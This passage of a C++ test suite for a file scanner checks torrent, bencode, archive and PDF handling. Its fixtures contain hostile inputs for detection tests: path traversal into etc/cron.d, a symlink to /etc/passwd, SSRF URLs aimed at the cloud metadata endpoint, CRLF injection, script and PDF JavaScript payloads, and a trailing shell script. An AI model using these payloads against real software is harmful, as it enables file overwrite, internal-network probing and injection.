    std::string clean_html = bytes_to_string(read_file_bytes(*s_html.output_path));
    CHECK(clean_html.find("javascript") == std::string::npos);
    CHECK(clean_html.find("ok.png 2x") != std::string::npos);

#ifdef WARDEN_HAS_LZMA
    // 3. XZ archive padded with >1 MiB of zeros followed by shell script -> MUST NOT return GREEN (detects trailing exec!)
    ByteVec clean_tar;
    append_tar_entry(clean_tar, "a.txt", '0', ascii_to_bytes("hello"));
    finish_tar(clean_tar);
    ByteVec xz_out(clean_tar.size() + 4096);
    size_t xz_pos = 0;
    lzma_ret lrc = lzma_easy_buffer_encode(1, LZMA_CHECK_CRC64, nullptr,
                                           clean_tar.data(), clean_tar.size(),
                                           xz_out.data(), &xz_pos, xz_out.size());
    CHECK_EQ(lrc, LZMA_OK);
    xz_out.resize(xz_pos);
    xz_out.insert(xz_out.end(), 1024 * 1024 + 4, 0);
    ByteVec sh = ascii_to_bytes("#!/bin/sh\nid\n");
    xz_out.insert(xz_out.end(), sh.begin(), sh.end());
    auto r_xz = scan_file(env.write_file("excess_zeros.tar.xz", xz_out));
    CHECK_EQ(r_xz.verdict, Verdict::RED);
    CHECK(finding_codes(r_xz).count("TAR_TRAILING_EXEC") == 1);
#endif
}

// --- BitTorrent / Bencode tests (v1.1.0) ---

std::string b_str(std::string_view s) {
    return std::to_string(s.size()) + ":" + std::string(s);
}

std::string b_int(int64_t v) {
    return "i" + std::to_string(v) + "e";
}

std::string b_list(const std::vector<std::string>& items) {
    std::string out = "l";
    for (const auto& it : items) out += it;
    out += "e";
    return out;
}

std::string b_dict(const std::vector<std::pair<std::string, std::string>>& kvs) {
    std::string out = "d";
    for (const auto& [k, v] : kvs) out += b_str(k) + v;
    out += "e";
    return out;
}

void test_bencode_parser_and_sha1_vectors() {
    // 1. FIPS 180-4 SHA-1 vectors
    CHECK_EQ(sha1_hex_bytes(nullptr, 0), std::string("da39a3ee5e6b4b0d3255bfef95601890afd80709"));
    const std::string abc = "abc";
    CHECK_EQ(sha1_hex_bytes(reinterpret_cast<const uint8_t*>(abc.data()), abc.size()),
             std::string("a9993e364706816aba3e25717850c26c9cd0d89d"));

    // 2. Valid Bencode with int64 extremes and exact raw slice bounds
    std::string raw = b_dict({
        {"a", b_int(std::numeric_limits<int64_t>::max())},
        {"b", b_int(std::numeric_limits<int64_t>::min())},
        {"c", b_list({b_str("hello"), b_int(0)})},
    });
    auto res = parse_bencode(reinterpret_cast<const uint8_t*>(raw.data()), raw.size());
    CHECK(res.ok);
    CHECK(!res.limit_hit);
    CHECK_EQ(res.consumed, raw.size());
    CHECK(res.anomalies.empty());
    CHECK_EQ(res.root.get("a")->integer, std::numeric_limits<int64_t>::max());
    CHECK_EQ(res.root.get("b")->integer, std::numeric_limits<int64_t>::min());

    // 3. Overflow, truncation, and non-canonical anomalies
    std::string ovf = "i9999999999999999999999999e";
    CHECK(!parse_bencode(reinterpret_cast<const uint8_t*>(ovf.data()), ovf.size()).ok);

    std::string bad_len = "9999999999999999999999:abc";
    CHECK(!parse_bencode(reinterpret_cast<const uint8_t*>(bad_len.data()), bad_len.size()).ok);

    std::string noncanon = "d1:bi-0e1:a01:x1:a1:ye";
    auto nc = parse_bencode(reinterpret_cast<const uint8_t*>(noncanon.data()), noncanon.size());
    CHECK(nc.ok);
    bool saw_dup = false, saw_unsorted = false, saw_nc_int = false, saw_nc_len = false;
    for (const auto& an : nc.anomalies) {
        if (an.kind == BencodeAnomalyKind::DuplicateKey) saw_dup = true;
        if (an.kind == BencodeAnomalyKind::UnsortedKeys) saw_unsorted = true;
        if (an.kind == BencodeAnomalyKind::NonCanonicalInt) saw_nc_int = true;
        if (an.kind == BencodeAnomalyKind::NonCanonicalLen) saw_nc_len = true;
    }
    CHECK(saw_dup && saw_unsorted && saw_nc_int && saw_nc_len);
    CHECK_EQ(nc.root.get_all("a").size(), size_t(2));

    // 4. Depth bomb & node budget limits fail closed
    std::string bomb(200, 'l');
    bomb.append(200, 'e');
    BencodeLimits lim;
    lim.max_depth = 64;
    auto bres = parse_bencode(reinterpret_cast<const uint8_t*>(bomb.data()), bomb.size(), lim);
    CHECK(!bres.ok);
    CHECK(bres.limit_hit);

    BencodeLimits nlim;
    nlim.max_nodes = 5;
    std::string many = "li1ei2ei3ei4ei5ei6ee";
    auto nres = parse_bencode(reinterpret_cast<const uint8_t*>(many.data()), many.size(), nlim);
    CHECK(!nres.ok);
    CHECK(nres.limit_hit);
}

void test_torrent_clean_v1_v2_and_hybrid() {
    TempEnv env;

    // 1. Clean v1 single-file torrent (also verify "%PDF-1.4" inside comment stays TORRENT, not PDF)
    std::string pieces20(20, '\xAB');
    std::string info_v1 = b_dict({
        {"length", b_int(12345)},
        {"name", b_str("ubuntu-24.04-desktop.iso")},
        {"piece length", b_int(16384)},
        {"pieces", b_str(pieces20)},
        {"private", b_int(1)},
    });
    std::string expected_v1_hash = sha1_hex_bytes(
        reinterpret_cast<const uint8_t*>(info_v1.data()), info_v1.size());
    std::string tor_v1 = b_dict({
        {"announce", b_str("https://tracker.example.org/announce")},
        {"announce-list", b_list({b_list({b_str("udp://tracker.example.org:6969/announce")})})},
        {"comment", b_str("ISO release notes (mentions %PDF-1.4 spec)")},
        {"created by", b_str("warden-test/1.1")},
        {"creation date", b_int(1734739200)},
        {"info", info_v1},
    });
    auto r1 = scan_file(env.write_str("ubuntu.torrent", tor_v1));
    CHECK_EQ(r1.detected_type, std::string("TORRENT"));
    CHECK_EQ(r1.verdict, Verdict::GREEN);
    CHECK(r1.metadata.contains("torrent"));
    const auto& m1 = r1.metadata["torrent"];
    CHECK_EQ(m1.get("version")->as_string(), std::string("v1"));
    CHECK_EQ(m1.get("infohash_v1")->as_string(), expected_v1_hash);
    CHECK_EQ(m1.get("file_count")->as_int(), int64_t(1));
    CHECK_EQ(m1.get("total_bytes")->as_int(), int64_t(12345));
    CHECK_EQ(m1.get("tracker_count")->as_int(), int64_t(2));
    CHECK(m1.get("private")->as_bool());

    // 2. Clean v2 torrent (BEP 52)
    std::string root32(32, '\x55');
    std::string file_tree_v2 = b_dict({
        {"chapter1.epub", b_dict({{"", b_dict({{"length", b_int(4096)}, {"pieces root", b_str(root32)}})}})},
    });
    std::string info_v2 = b_dict({
        {"file tree", file_tree_v2},
        {"meta version", b_int(2)},
        {"name", b_str("chapter1.epub")},
        {"piece length", b_int(16384)},
    });
    std::string expected_v2_hash = sha256_hex_bytes(
        reinterpret_cast<const uint8_t*>(info_v2.data()), info_v2.size());
    std::string tor_v2 = b_dict({
        {"announce", b_str("https://tracker.example.org/v2")},
        {"info", info_v2},
        {"piece layers", b_dict({{root32, b_str(root32)}})},
    });
    auto r2 = scan_file(env.write_str("book_v2.torrent", tor_v2));
    CHECK_EQ(r2.detected_type, std::string("TORRENT"));
    CHECK_EQ(r2.verdict, Verdict::GREEN);
    CHECK_EQ(r2.metadata["torrent"].get("version")->as_string(), std::string("v2"));
    CHECK_EQ(r2.metadata["torrent"].get("infohash_v2")->as_string(), expected_v2_hash);
    CHECK_EQ(r2.metadata["torrent"].get("file_count")->as_int(), int64_t(1));

    // 3. Clean hybrid (v1 + v2) multi-file torrent with BEP 52 .pad alignment file
    std::string pieces40(40, '\x11');
    std::string hybrid_files = b_list({
        b_dict({{"length", b_int(5000)}, {"path", b_list({b_str("01.flac")})}}),
        b_dict({{"attr", b_str("p")}, {"length", b_int(11384)}, {"path", b_list({b_str(".pad"), b_str("11384")})}}),
        b_dict({{"length", b_int(3000)}, {"path", b_list({b_str("02.flac")})}}),
    });
    std::string hybrid_tree = b_dict({
        {"01.flac", b_dict({{"", b_dict({{"length", b_int(5000)}, {"pieces root", b_str(root32)}})}})},
        {"02.flac", b_dict({{"", b_dict({{"length", b_int(3000)}, {"pieces root", b_str(root32)}})}})},
    });
    std::string info_hyb = b_dict({
        {"file tree", hybrid_tree},
        {"files", hybrid_files},
        {"meta version", b_int(2)},
        {"name", b_str("Classical_Album_FLAC")},
        {"piece length", b_int(16384)},
        {"pieces", b_str(pieces40)},
    });
    std::string tor_hyb = b_dict({
        {"announce", b_str("https://tracker.example.org/hybrid")},
        {"info", info_hyb},
    });
    auto r3 = scan_file(env.write_str("album_hybrid.torrent", tor_hyb));
    CHECK_EQ(r3.detected_type, std::string("TORRENT"));
    CHECK_EQ(r3.verdict, Verdict::GREEN);
    CHECK_EQ(r3.metadata["torrent"].get("version")->as_string(), std::string("hybrid"));
    CHECK_EQ(r3.metadata["torrent"].get("file_count")->as_int(), int64_t(2));
    CHECK_EQ(r3.metadata["torrent"].get("total_bytes")->as_int(), int64_t(8000));
    CHECK(finding_codes(r3).count("TORRENT_HYBRID_MISMATCH") == 0);
}

void test_torrent_traversal_symlinks_bidi_nul_and_double_ext() {
    TempEnv env;
    std::string pieces20(20, '\x22');

    // 1. Multi-file with path traversal, NUL byte, Unicode RLO, double-ext .mkv.lnk, and escaping BEP 47 symlink
    std::string nul_name = std::string("movie.mkv") + '\0' + ".exe";
    std::string bidi_name = std::string("photo_") + "\xE2\x80\xAE" + "gpj.exe";
    std::string bad_files = b_list({
        b_dict({{"length", b_int(100)}, {"path", b_list({b_str(".."), b_str(".."), b_str("etc"), b_str("cron.d"), b_str("pwn")})}}),
        b_dict({{"length", b_int(100)}, {"path", b_list({b_str(nul_name)})}}),
        b_dict({{"length", b_int(100)}, {"path", b_list({b_str(bidi_name)})}}),
        b_dict({{"length", b_int(100)}, {"path", b_list({b_str("trailer.mkv.lnk")})}}),
        b_dict({{"attr", b_str("l")}, {"path", b_list({b_str("sub"), b_str("escape")})},
                {"symlink path", b_list({b_str(".."), b_str(".."), b_str("etc"), b_str("passwd")})}}),
    });
    std::string tor_bad = b_dict({
        {"announce", b_str("https://tracker.example.org/announce")},
        {"info", b_dict({
            {"files", bad_files},
            {"name", b_str("Release")},
            {"piece length", b_int(16384)},
            {"pieces", b_str(pieces20)},
        })},
    });
    auto rb = scan_file(env.write_str("bad_paths.torrent", tor_bad));
    CHECK_EQ(rb.verdict, Verdict::RED);
    auto codes = finding_codes(rb);
    CHECK(codes.count("TORRENT_PATH_TRAVERSAL") == 1);
    CHECK(codes.count("TORRENT_NUL_BYTE_PATH") == 1);
    CHECK(codes.count("TORRENT_FILENAME_BIDI_SPOOF") == 1);
    CHECK(codes.count("TORRENT_FILENAME_DOUBLE_EXT_EXEC") == 1);
    CHECK(codes.count("TORRENT_DANGEROUS_SYMLINK") == 1);

    // 2. Path traversal hidden only in `path.utf-8` (differential evasion)
    std::string diff_files = b_list({
        b_dict({
            {"length", b_int(100)},
            {"path", b_list({b_str("safe.txt")})},
            {"path.utf-8", b_list({b_str(".."), b_str("pwn.txt")})},
        }),
    });
    std::string tor_diff = b_dict({
        {"info", b_dict({
            {"files", diff_files},
            {"name", b_str("Folder")},
            {"piece length", b_int(16384)},
            {"pieces", b_str(pieces20)},
        })},
    });
    auto rd = scan_file(env.write_str("utf8_diff.torrent", tor_diff));
    CHECK_EQ(rd.verdict, Verdict::RED);
    CHECK(finding_codes(rd).count("TORRENT_PATH_TRAVERSAL") == 1);

    // 3. Internal (non-escaping) BEP 47 symlink -> YELLOW (TORRENT_SYMLINK_ENTRY, not DANGER)
    std::string sym_files = b_list({
        b_dict({{"length", b_int(100)}, {"path", b_list({b_str("docs"), b_str("readme.txt")})}}),
        b_dict({{"attr", b_str("l")}, {"path", b_list({b_str("sub"), b_str("link_readme")})},
                {"symlink path", b_list({b_str(".."), b_str("docs"), b_str("readme.txt")})}}),
    });
    std::string tor_sym = b_dict({
        {"info", b_dict({
            {"files", sym_files},
            {"name", b_str("DocsPkg")},
            {"piece length", b_int(16384)},
            {"pieces", b_str(pieces20)},
        })},
    });
    auto rs = scan_file(env.write_str("internal_sym.torrent", tor_sym));
    CHECK_EQ(rs.verdict, Verdict::YELLOW);
    CHECK(finding_codes(rs).count("TORRENT_SYMLINK_ENTRY") == 1);
    CHECK(finding_codes(rs).count("TORRENT_DANGEROUS_SYMLINK") == 0);
}

void test_torrent_media_bait_software_shortcuts_and_spoofed_exec() {
    TempEnv env;
    std::string pieces20(20, '\x33');

    // 1. Fake movie release with codec installer executable -> RED (TORRENT_MEDIA_BAIT_EXEC)
    std::string bait_files = b_list({
        b_dict({{"length", b_int(1000)}, {"path", b_list({b_str("Movie.2025.1080p.mkv")})}}),
        b_dict({{"length", b_int(2000)}, {"path", b_list({b_str("Install_Codec.exe")})}}),
    });
    std::string tor_bait = b_dict({
        {"info", b_dict({
            {"files", bait_files},
            {"name", b_str("Dune.2024.1080p.BluRay.x264")},
            {"piece length", b_int(16384)},
            {"pieces", b_str(pieces20)},
        })},
    });
    auto rbait = scan_file(env.write_str("fake_movie.torrent", tor_bait));
    CHECK_EQ(rbait.verdict, Verdict::RED);
    CHECK(finding_codes(rbait).count("TORRENT_MEDIA_BAIT_EXEC") == 1);

    // 2. Normal software torrent with .dmg + .url shortcut -> YELLOW (not RED)
    std::string sw_files = b_list({
        b_dict({{"length", b_int(1000)}, {"path", b_list({b_str("App-1.0.dmg")})}}),
        b_dict({{"length", b_int(100)}, {"path", b_list({b_str("Homepage.url")})}}),
    });
    std::string tor_sw = b_dict({
        {"info", b_dict({
            {"files", sw_files},
            {"name", b_str("MyUtility-v1.0")},
            {"piece length", b_int(16384)},
            {"pieces", b_str(pieces20)},
        })},
    });
    auto rsw = scan_file(env.write_str("utility.torrent", tor_sw));
    CHECK_EQ(rsw.verdict, Verdict::YELLOW);
    auto swc = finding_codes(rsw);
    CHECK(swc.count("TORRENT_EXECUTABLE_ENTRY") == 1);
    CHECK(swc.count("TORRENT_SHORTCUT_ENTRY") == 1);
    CHECK(swc.count("TORRENT_MEDIA_BAIT_EXEC") == 0);

    // 3. Mach-O binary disguised with .torrent extension -> RED (EXTENSION_SPOOF_EXEC)
    ByteVec fake_macho = {0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00, 0x00, 0x01};
    auto rspoof = scan_file(env.write_file("movie.torrent", fake_macho));
    CHECK_EQ(rspoof.detected_type, std::string("MACHO"));
    CHECK_EQ(rspoof.verdict, Verdict::RED);
    CHECK(finding_codes(rspoof).count("EXTENSION_SPOOF_EXEC") == 1);
}

void test_torrent_ssrf_url_injection_xss_and_trailing_polyglot() {
    TempEnv env;
    std::string pieces20(20, '\x44');
    std::string clean_info = b_dict({
        {"length", b_int(100)},
        {"name", b_str("notes.txt")},
        {"piece length", b_int(16384)},
        {"pieces", b_str(pieces20)},
    });

    // 1. SSRF private tracker & webseed URLs (IPv4 loopback, decimal IP, cloud metadata, IPv6 ::1) -> YELLOW
    std::string tor_ssrf = b_dict({
        {"announce", b_str("http://127.0.0.1:8080/announce")},
        {"announce-list", b_list({b_list({
            b_str("http://[::1]:9091/transmission/rpc"),
            b_str("http://2130706433/probe"),
        })})},
        {"info", clean_info},
        {"url-list", b_list({
            b_str("http://169.254.169.254/latest/meta-data/"),
            b_str("http://[::ffff:127.0.0.1]/secret"),
        })},
    });
    auto rssrf = scan_file(env.write_str("ssrf.torrent", tor_ssrf));
    CHECK_EQ(rssrf.verdict, Verdict::YELLOW);
    auto sc = finding_codes(rssrf);
    CHECK(sc.count("TORRENT_PRIVATE_TRACKER_URL") == 1);
    CHECK(sc.count("TORRENT_PRIVATE_WEBSEED_URL") == 1);

    // 2. CRLF URL injection + file:// webseed + <script> XSS in comment -> RED
    std::string tor_inj = b_dict({
        {"announce", b_str("http://tracker.example.org/announce\r\nX-Injected: 1")},
        {"comment", b_str("Download <script>alert(1)</script>")},
        {"info", clean_info},
        {"url-list", b_str("file:///etc/passwd")},
    });
    auto rinj = scan_file(env.write_str("inj.torrent", tor_inj));
    CHECK_EQ(rinj.verdict, Verdict::RED);
    auto ic = finding_codes(rinj);
    CHECK(ic.count("TORRENT_URL_INJECTION") == 1);
    CHECK(ic.count("TORRENT_SUSPICIOUS_URL") == 1);
    CHECK(ic.count("TORRENT_METADATA_SCRIPT") == 1);

    // 3. Trailing benign data -> YELLOW; trailing ELF binary -> RED
    std::string tor_base = b_dict({{"info", clean_info}});
    auto rtail_w = scan_file(env.write_str("tail_warn.torrent", tor_base + "EXTRA_DATA"));
    CHECK_EQ(rtail_w.verdict, Verdict::YELLOW);
    CHECK(finding_codes(rtail_w).count("TORRENT_TRAILING_DATA") == 1);

    ByteVec tor_elf = ascii_to_bytes(tor_base);
    ByteVec elf_hdr = make_valid_elf64_le_header();
    tor_elf.insert(tor_elf.end(), elf_hdr.begin(), elf_hdr.end());
    auto rtail_e = scan_file(env.write_file("tail_exec.torrent", tor_elf));
    CHECK_EQ(rtail_e.verdict, Verdict::RED);
    CHECK(finding_codes(rtail_e).count("TORRENT_TRAILING_EXEC") == 1);
}

void test_torrent_evasions_nested_archives_and_v1_rules_compat() {
    TempEnv env;
    std::string pieces20(20, '\x66');
    std::string root32(32, '\x77');

    // 1. Bencode depth bomb -> RED (TORRENT_BENCODE_BOMB)
    std::string bomb = "d4:info" + std::string(200, 'l') + std::string(200, 'e') + "e";
    auto rbomb = scan_file(env.write_str("bomb.torrent", bomb));
    CHECK_EQ(rbomb.verdict, Verdict::RED);
    CHECK(finding_codes(rbomb).count("TORRENT_BENCODE_BOMB") == 1);

    // 2. Duplicate `info` key (parser-differential) -> RED (TORRENT_DUPLICATE_KEY)
    std::string clean_info = b_dict({
        {"length", b_int(100)},
        {"name", b_str("clean.txt")},
        {"piece length", b_int(16384)},
        {"pieces", b_str(pieces20)},
    });
    std::string evil_info = b_dict({
        {"length", b_int(100)},
        {"name", b_str("evil.sh")},
        {"piece length", b_int(16384)},
        {"pieces", b_str(pieces20)},
    });
    std::string dup_tor = "d4:info" + clean_info + "4:info" + evil_info + "e";
    auto rdup = scan_file(env.write_str("dup_info.torrent", dup_tor));
    CHECK_EQ(rdup.verdict, Verdict::RED);
    auto dc = finding_codes(rdup);
    CHECK(dc.count("TORRENT_DUPLICATE_KEY") == 1);
    CHECK(dc.count("TORRENT_EXECUTABLE_ENTRY") == 1); // second `info` was also inspected!

    // 3. Corrupt .torrent with embedded ELF payload -> fail-closed RED
    ByteVec corrupt_elf = ascii_to_bytes("d4:info999:truncated");
    ByteVec elf_hdr = make_valid_elf64_le_header();
    corrupt_elf.insert(corrupt_elf.end(), elf_hdr.begin(), elf_hdr.end());
    auto rcor = scan_file(env.write_file("corrupt.torrent", corrupt_elf));
    CHECK_EQ(rcor.verdict, Verdict::RED);
    auto cc = finding_codes(rcor);
    CHECK(cc.count("TORRENT_CORRUPT") == 1);
    CHECK(cc.count("TORRENT_EMBEDDED_EXEC") == 1);

    // 4. Hybrid v1/v2 divergence hiding executable only in v2 `file tree`
    std::string div_files = b_list({
        b_dict({{"length", b_int(500)}, {"path", b_list({b_str("readme.txt")})}}),
    });
    std::string div_tree = b_dict({
        {"readme.txt", b_dict({{"", b_dict({{"length", b_int(500)}, {"pieces root", b_str(root32)}})}})},
        {"payload.exe", b_dict({{"", b_dict({{"length", b_int(500)}, {"pieces root", b_str(root32)}})}})},
    });
    std::string tor_div = b_dict({
        {"info", b_dict({
            {"file tree", div_tree},
            {"files", div_files},
            {"meta version", b_int(2)},
            {"name", b_str("Series.S01E01.1080p")},
            {"piece length", b_int(16384)},
            {"pieces", b_str(pieces20)},
        })},
    });
    auto rdiv = scan_file(env.write_str("hybrid_div.torrent", tor_div));
    CHECK_EQ(rdiv.verdict, Verdict::RED);
    auto divc = finding_codes(rdiv);
    CHECK(divc.count("TORRENT_HYBRID_MISMATCH") == 1);
    CHECK(divc.count("TORRENT_MEDIA_BAIT_EXEC") == 1);

    // 5. Non-canonical Bencode & pieces count mismatch -> YELLOW
    std::string bad_pieces(40, '\x99'); // 2 pieces for a 100-byte file with 16384 piece length
    std::string noncanon_tor = "d4:infod6:lengthi100e4:name5:a.txt12:piece lengthi16384e6:pieces" +
                               b_str(bad_pieces) + "e7:commenti-0ee";
    auto rnc = scan_file(env.write_str("noncanon.torrent", noncanon_tor));
    CHECK_EQ(rnc.verdict, Verdict::YELLOW);
    auto ncc = finding_codes(rnc);
    CHECK(ncc.count("TORRENT_NONCANONICAL_BENCODE") == 1);
    CHECK(ncc.count("TORRENT_PIECES_MISMATCH") == 1);

    // 6. Malicious .torrent nested inside ZIP and TAR.GZ -> RED
    std::string nested_tor = b_dict({
        {"info", b_dict({
            {"files", b_list({b_dict({{"length", b_int(10)}, {"path", b_list({b_str(".."), b_str("escape.txt")})}})})},
            {"name", b_str("Outer")},
            {"piece length", b_int(16384)},
            {"pieces", b_str(pieces20)},
        })},
    });
    ZipWriter zw;
    zw.add_entry("inner.torrent", nested_tor);
    ByteVec zip_bytes = zw.finish_to_buffer();
    auto rzip = scan_file(env.write_file("bundle.zip", zip_bytes));
    CHECK_EQ(rzip.verdict, Verdict::RED);
    CHECK(finding_codes(rzip).count("TORRENT_PATH_TRAVERSAL") == 1);

    ByteVec tar_raw;
    append_tar_entry(tar_raw, "inner.torrent", '0', ascii_to_bytes(nested_tor));
    finish_tar(tar_raw);
    auto rtgz = scan_file(env.write_file("bundle.tar.gz", gzip_compress_bytes(tar_raw)));
    CHECK_EQ(rtgz.verdict, Verdict::RED);
    CHECK(finding_codes(rtgz).count("TORRENT_PATH_TRAVERSAL") == 1);

    // 7. Backward compatibility: v1.0.0 rules.toml (omitting [torrent]) still parses cleanly
    std::string v1_rules_text(kEmbeddedRulesToml);
    size_t tor_pos = v1_rules_text.find("\n[torrent]");
    CHECK(tor_pos != std::string::npos);
    Rules compat = parse_rules_toml(v1_rules_text.substr(0, tor_pos));
    CHECK(compat.torrent.max_bencode_depth > 0);
    CHECK(compat.torrent.top_level_keys.count("info") == 1);
}

void test_large_pdf_over_512mib_mmap_and_commented_trailer() {
    TempEnv env;

    // 1. MappedFile handles empty files, normal files, and throws on missing paths
    std::string empty_path = env.write_str("empty.bin", "");
    MappedFile mf_empty = MappedFile::open(empty_path);
    CHECK(mf_empty.empty());
    CHECK_EQ(mf_empty.size(), size_t(0));
    CHECK(mf_empty.view().empty());

    bool threw_missing = false;
    try {
        (void)MappedFile::open((env.root / "does_not_exist.pdf").string());
    } catch (const std::exception&) {
        threw_missing = true;
    }
    CHECK(threw_missing);

    // 2. Sparse >512 MiB clean PDF (exceeds kDefaultMaxReadBytes without allocating 520 MiB RAM or disk blocks)
    const uint64_t kHugeStreamLen = kDefaultMaxReadBytes + (8ULL * 1024 * 1024); // 520 MiB
    auto write_sparse_pdf = [&](const std::string& name, const std::string& tail_objects, std::string& out_path) -> bool {
        out_path = (env.root / name).string();
        std::string head =
            "%PDF-1.7\n"
            "1 0 obj\n"
            "<< /Type /Catalog /Pages 2 0 R >>\n"
            "endobj\n"
            "2 0 obj\n"
            "<< /Type /Pages /Kids [3 0 R] /Count 1 >>\n"
            "endobj\n"
            "3 0 obj\n"
            "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\n"
            "endobj\n"
            "4 0 obj\n"
            "<< /Type /XObject /Subtype /Image /Width 100 /Height 100 /BitsPerComponent 8 /ColorSpace /DeviceRGB /Length " +
            std::to_string(kHugeStreamLen) + " >>\nstream\n";
        std::string tail =
            "\nendstream\n"
            "endobj\n" +
            tail_objects +
            "% xtrailer trailer << /Encrypt 99 0 R >>\n"
            "trailer\n<< /Size 10 /Root 1 0 R >>\n"
            "%%EOF\n";

        int fd = ::open(out_path.c_str(), O_WRONLY | O_CREAT | O_TRUNC, 0600);
        if (fd < 0) return false;
        bool ok = (::write(fd, head.data(), head.size()) == static_cast<ssize_t>(head.size()));
        off_t tail_off = static_cast<off_t>(head.size() + kHugeStreamLen);
        ok = ok && (::lseek(fd, tail_off, SEEK_SET) == tail_off);
        ok = ok && (::write(fd, tail.data(), tail.size()) == static_cast<ssize_t>(tail.size()));
        ::close(fd);
        return ok;
    };

    std::string clean_big;
    CHECK(write_sparse_pdf("big_clean.pdf", "", clean_big));
    FileReport r_clean = scan_file(clean_big);
    CHECK_EQ(r_clean.detected_type, std::string("PDF"));
    CHECK(r_clean.size > kDefaultMaxReadBytes);
    CHECK_EQ(r_clean.verdict, Verdict::GREEN);
    // Commented '% xtrailer trailer << /Encrypt ... >>' must NOT trigger PDF_ENCRYPTED
    CHECK(finding_codes(r_clean).count("PDF_ENCRYPTED") == 0);

    // 3. Sparse >512 MiB malicious PDF with /JavaScript placed AFTER the 520 MiB stream
    std::string evil_big;
    CHECK(write_sparse_pdf(
        "big_evil.pdf",
        "5 0 obj\n<< /S /JavaScript /JS (app.alert(1)) >>\nendobj\n",
        evil_big));
    FileReport r_evil = scan_file(evil_big);
    CHECK_EQ(r_evil.detected_type, std::string("PDF"));
    CHECK(r_evil.size > kDefaultMaxReadBytes);
    CHECK_EQ(r_evil.verdict, Verdict::RED);
    CHECK(finding_codes(r_evil).count("PDF_JAVASCRIPT") == 1);
}

void test_embedded_exec_header_validation_eliminates_random_collisions() {
    TempEnv env;

    // 1. Random/garbage bytes after bare 4-byte magics must NOT trigger false positives
    ByteVec noise;
    auto append_bytes = [&](std::initializer_list<uint8_t> bs) {
        noise.insert(noise.end(), bs.begin(), bs.end());
    };
    append_bytes({0xFE, 0xED, 0xFA, 0xCF, 0x99, 0x88, 0x77, 0x66, 0x55, 0x44, 0x33, 0x22,
                  0x11, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x01, 0x02, 0x03, 0x04, 0x05,
                  0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x0D}); // bogus Mach-O 64 BE
    append_bytes({0xCE, 0xFA, 0xED, 0xFE, 0x99, 0x88, 0x77, 0x66, 0x55, 0x44, 0x33, 0x22,
                  0x11, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x01, 0x02, 0x03, 0x04, 0x05,
                  0x06, 0x07, 0x08, 0x09}); // bogus Mach-O 32 LE
    append_bytes({0xCF, 0xFA, 0xED, 0xFE, 0x12, 0x34, 0x56, 0x78, 0x00, 0x00, 0x00, 0x00,
                  0x99, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}); // bogus Mach-O 64 LE
    append_bytes({0x7F, 'E', 'L', 'F', 0x99, 0x88, 0x77, 0x66, 0, 0, 0, 0, 0, 0, 0, 0,
                  0xFF, 0xFF, 0xFF, 0xFF, 0x99, 0, 0, 0}); // bogus ELF
    append_bytes({0xCA, 0xFE, 0xBA, 0xBE, 0x12, 0x34, 0x56, 0x78, 0x9A, 0xBC, 0xDE, 0xF0,
                  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0}); // bogus CAFEBABE
    CHECK(scan_embedded_exec_signatures(noise).empty());

    // Linearized PDF (2 %%EOF markers) with image stream containing those random 4-byte magics -> GREEN
    std::string lin_head =
        "%PDF-1.7\n"
        "1 0 obj\n<< /Linearized 1 >>\nendobj\n"
        "%%EOF\n"
        "2 0 obj\n<< /Type /XObject /Subtype /Image /Width 10 /Height 10 /BitsPerComponent 8 "
        "/ColorSpace /DeviceRGB /Length " + std::to_string(noise.size()) + " >>\nstream\n";
    std::string lin_tail = "\nendstream\nendobj\ntrailer\n<< /Size 3 >>\n%%EOF\n";
    ByteVec lin_pdf = ascii_to_bytes(lin_head);
    lin_pdf.insert(lin_pdf.end(), noise.begin(), noise.end());
    ByteVec lin_tail_b = ascii_to_bytes(lin_tail);
    lin_pdf.insert(lin_pdf.end(), lin_tail_b.begin(), lin_tail_b.end());
    auto r_lin_clean = scan_file(env.write_file("linearized_artbook.pdf", lin_pdf));
    CHECK_EQ(r_lin_clean.verdict, Verdict::GREEN);

    // 2. Valid executable headers MUST still be caught
    // 2a. Valid Mach-O 64-bit LE (arm64, MH_EXECUTE)
    ByteVec macho64_arm64 = {
        0xCF, 0xFA, 0xED, 0xFE, // MH_MAGIC_64
        0x0C, 0x00, 0x00, 0x01, // CPU_TYPE_ARM64 (0x0100000C)
        0x00, 0x00, 0x00, 0x00, // cpusubtype
        0x02, 0x00, 0x00, 0x00, // MH_EXECUTE
        0x10, 0x00, 0x00, 0x00, // ncmds = 16
        0x00, 0x08, 0x00, 0x00, // sizeofcmds = 2048
        0x85, 0x00, 0x20, 0x00, // flags
        0x00, 0x00, 0x00, 0x00, // reserved = 0
    };
    CHECK_EQ(scan_embedded_exec_signatures(macho64_arm64).size(), size_t(1));

    // 2b. Valid Mach-O 64-bit BE (ppc64, MH_EXECUTE)
    ByteVec macho64_be = {
        0xFE, 0xED, 0xFA, 0xCF, // MH_CIGAM_64 / BE
        0x01, 0x00, 0x00, 0x12, // CPU_TYPE_POWERPC64
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x02, // MH_EXECUTE
        0x00, 0x00, 0x00, 0x08, // ncmds
        0x00, 0x00, 0x04, 0x00, // sizeofcmds
        0x00, 0x00, 0x00, 0x85, // flags
        0x00, 0x00, 0x00, 0x00, // reserved
    };
    CHECK_EQ(scan_embedded_exec_signatures(macho64_be).size(), size_t(1));

    // 2c. Valid Mach-O 32-bit LE (i386, MH_EXECUTE)
    ByteVec macho32_le = {
        0xCE, 0xFA, 0xED, 0xFE, // MH_MAGIC
        0x07, 0x00, 0x00, 0x00, // CPU_TYPE_I386
        0x03, 0x00, 0x00, 0x00,
        0x02, 0x00, 0x00, 0x00, // MH_EXECUTE
        0x0C, 0x00, 0x00, 0x00, // ncmds
        0x00, 0x04, 0x00, 0x00, // sizeofcmds
        0x85, 0x00, 0x00, 0x00, // flags
    };
    CHECK_EQ(scan_embedded_exec_signatures(macho32_le).size(), size_t(1));

    // 2d. Valid Mach-O Fat (Universal binary: 2 archs, arm64 first)
    ByteVec macho_fat = {
